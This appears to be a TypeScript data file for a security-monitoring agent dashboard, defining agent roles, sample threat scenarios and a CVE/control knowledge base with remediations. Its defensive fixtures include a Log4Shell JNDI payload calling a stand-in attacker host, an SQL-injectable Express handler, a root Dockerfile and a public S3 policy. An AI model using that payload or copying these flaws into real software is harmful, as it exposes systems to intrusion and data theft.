import { ThreatScenario, KnowledgeItem, AgentInfo } from './types';

export const SYSTEM_AGENTS: AgentInfo[] = [
  {
    id: 'log-monitor',
    name: 'Log Monitor Agent',
    role: 'Real-time Telemetry & Ingestion',
    description: 'Scans continuous operational logs, syslogs, and VPC flows to identify active exploits or traffic anomalies.',
    icon: 'Terminal',
    color: 'emerald',
  },
  {
    id: 'threat-intel',
    name: 'Threat Intelligence Agent',
    role: 'CVE & Threat Feed Analyzer',
    description: 'Correlates discovered activity with global threat databases (NVD), known IOCs, and active CVE vectors.',
    icon: 'ShieldAlert',
    color: 'amber',
  },
  {
    id: 'vuln-scanner',
    name: 'Vulnerability Scanner Agent',
    role: 'Artifact & API Auditor',
    description: 'Audits source code, API contracts, Docker configurations, and IAM rules for static vulnerabilities.',
    icon: 'Cpu',
    color: 'blue',
  },
  {
    id: 'incident-response',
    name: 'Incident Response Agent',
    role: 'Immediate Playbook Remediation',
    description: 'Generates real-time containment procedures, patching snippets, and security playbook steps.',
    icon: 'Zap',
    color: 'rose',
  },
  {
    id: 'policy-checker',
    name: 'Policy Checker Agent',
    role: 'Compliance & Standard Alignment',
    description: 'Validates configuration shifts, code commits, and threat responses against NIST CSF, ISO 27001, and SOC2.',
    icon: 'CheckSquare',
    color: 'violet',
  }
];

export const SCENARIOS: ThreatScenario[] = [
  {
    id: 'scen-log4j',
    name: 'Log4Shell (CVE-2021-44228) Active Exploit',
    category: 'Remote Code Execution',
    description: 'An inbound web application request contains a JNDI injection payload targeting vulnerable loggers.',
    type: 'log',
    rawInput: `2026-06-13 14:32:01.402 [HTTP-8080-6] INFO org.apache.solr.servlet.SolrDispatchFilter [ip=185.220.101.44] - query=\${jndi:ldap://attacker-controlled-server.com:1389/Exploit} status=200 user_agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\n2026-06-13 14:32:02.110 [SYSTEM] ERROR java.naming.NamingException: LDAP connection failed to attacker-controlled-server.com\n2026-06-13 14:32:02.250 [SYSTEM] INFO Loading foreign payload class "Exploit.class" into java memory context.`,
    affectedComponent: 'solr-search-service-v2'
  },
  {
    id: 'scen-sqli',
    name: 'Unsanitized Database Query (SQLi)',
    category: 'Vulnerable Code Commit',
    description: 'A newly proposed Node.js/Express controller query concatenates URL input directly into the SQL string.',
    type: 'code',
    rawInput: `import { Request, Response } from 'express';\nimport db from './db';\n\nexport async function getUserProfile(req: Request, res: Response) {\n  const userId = req.query.id;\n  // SEVERE: Unsanitized database input allows structural query manipulation\n  const sqlQuery = "SELECT id, username, email, active_session FROM users WHERE id = '" + userId + "'";\n  \n  db.query(sqlQuery, (err, result) => {\n    if (err) {\n      return res.status(500).json({ error: err.message });\n    }\n    res.json(result.rows);\n  });\n}`,
    affectedComponent: 'user-management-api'
  },
  {
    id: 'scen-docker-root',
    name: 'Insecure S3 Policy & Root Dockerfile',
    category: 'Cloud Infrastructure Flaw',
    description: 'Docker build configurations run processes inside as root privilege, and accompanying S3 bucket configs allow read access to the general public.',
    type: 'config',
    rawInput: `# Docker Configuration\nFROM node:18-alpine\nWORKDIR /usr/src/app\n# VIOLATION: Default process privileges remain as ROOT\nUSER root\nCOPY package*.json ./\nRUN npm install\nCOPY . .\nEXPOSE 3000\nCMD ["node", "server.js"]\n\n---\n# AWS S3 Bucket policy snippet\n{\n  "Version": "2012-10-17",\n  "Statement": [\n    {\n      "Sid": "PublicAccessWarning",\n      "Effect": "Allow",\n      "Principal": "*",\n      "Action": "s3:GetObject",\n      "Resource": "arn:aws:s3:::prod-customer-backups/*"\n    }\n  ]\n}`,
    affectedComponent: 'customer-data-warehouse'
  },
  {
    id: 'scen-bruteforce',
    name: 'SSH Auth Brute-Force Sequence',
    category: 'Access Abuse / Authentication Bypass',
    description: 'Repeated authentication login failure logs originating from a single IP targeting the SSH root user account.',
    type: 'log',
    rawInput: `Jun 13 09:12:10 prod-bastion-host sshd[12040]: Failed password for invalid user admin from 45.143.203.11 port 49212 ssh2\nJun 13 09:12:12 prod-bastion-host sshd[12042]: Failed password for invalid user root from 45.143.203.11 port 49244 ssh2\nJun 13 09:12:14 prod-bastion-host sshd[12048]: Failed password for invalid user guest from 45.143.203.11 port 49298 ssh2\nJun 13 09:12:16 prod-bastion-host sshd[12056]: Accepted password for root from 45.143.203.11 port 49301 ssh2\nJun 13 09:12:18 prod-bastion-host sshd[12060]: pam_unix(sshd:session): session opened for user root by (uid=0)`,
    affectedComponent: 'edge-gateway-bastion'
  },
  {
    id: 'scen-compliance-nist',
    name: 'NIST CSF Access Control Baseline',
    category: 'Compliance Audit Request',
    description: 'Checking alignment with NIST CSF PR.AC-1 to ensure robust multi-factor authentication (MFA) and authorization enforcement.',
    type: 'policy',
    rawInput: `We need to implement a formal compliance review matching PR.AC-1 and PR.AC-4 requirements:\n1. All user sessions must require MFA with hardware tokens or timed TOTP.\n2. Inactive sessions must expire automatically after 15 minutes.\n3. Session tokens must use secure cookies with HttpOnly, Secure, and SameSite=Strict attributes.\nProvide guidance verifying if these controls are properly addressed and recommend gaps.`,
    affectedComponent: 'identity-core-provider'
  }
];

export const KNOWLEDGE_BASE: KnowledgeItem[] = [
  {
    id: 'kb-001',
    title: 'CVE-2021-44228: Log4Shell Vulnerability Profile',
    category: 'CVE',
    description: 'Apache Log4j2 JNDI features do not protect against attacker-controlled LDAP endpoints, allowing complete remote code execution via class deserialization.',
    remediation: 'Upgrade Apache Log4j dependencies to version 2.16.0 or greater. Alternatively, set system property log4j2.formatMsgNoLookups=true or remove the JndiLookup class from the classpath.'
  },
  {
    id: 'kb-002',
    title: 'OWASP Top 10 A03:2021 - SQL Injection Guidance',
    category: 'Control',
    description: 'SQL Injection occurs when user inputs are directly concatenated to query structures, enabling attackers to bypass authentication or command execution.',
    standard: 'OWASP A03 / NIST SP 800-53 IA-2',
    remediation: 'Always use Parameterized Queries, prepared statements, or modern Object-Relational Mappers (ORMs). Validate input syntax with strict schemas (e.g. zod/joi/yup).'
  },
  {
    id: 'kb-003',
    title: 'NIST CSF PR.AC-1: Access Control & Logical Credentials',
    category: 'Control',
    description: 'Identities and physical/logical access credentials are managed, authorized, and restricted in compliance with organizational policy and security models.',
    standard: 'NIST CSF v1.1 PR.AC-1',
    remediation: 'Implement multi-factor authentication across all administration environments. Track credentials lifecycle, review access lists quarterly, and use Principle of Least Privilege.'
  },
  {
    id: 'kb-004',
    title: 'ISO 27001 A.8.15: Logging and Event Telemetry Controls',
    category: 'Control',
    description: 'Ensure logs recording user activities, exceptions, and security events are produced, kept, automated, and regularly audited to prevent insider tampering.',
    standard: 'ISO 27001:2022 A.8.15',
    remediation: 'Centralize log ingestion to a read-only secure environment (e.g. SIEM / write-once S3 logs). Establish automated alerts for privilege escalations or structural code updates.'
  },
  {
    id: 'kb-005',
    title: 'CVE-2023-38646: Metabase Pre-Auth RCE Threat Intelligence',
    category: 'CVE',
    description: 'Metabase pre-authentication endpoints validate setup fields with unsanitized parameters, enabling shell command substitution during initialization payloads.',
    remediation: 'Ensure Metabase setups are updated past version 0.46.6. Revoke access to setup routing endpoints via firewalls when initial boot scripts have completed.'
  }
];
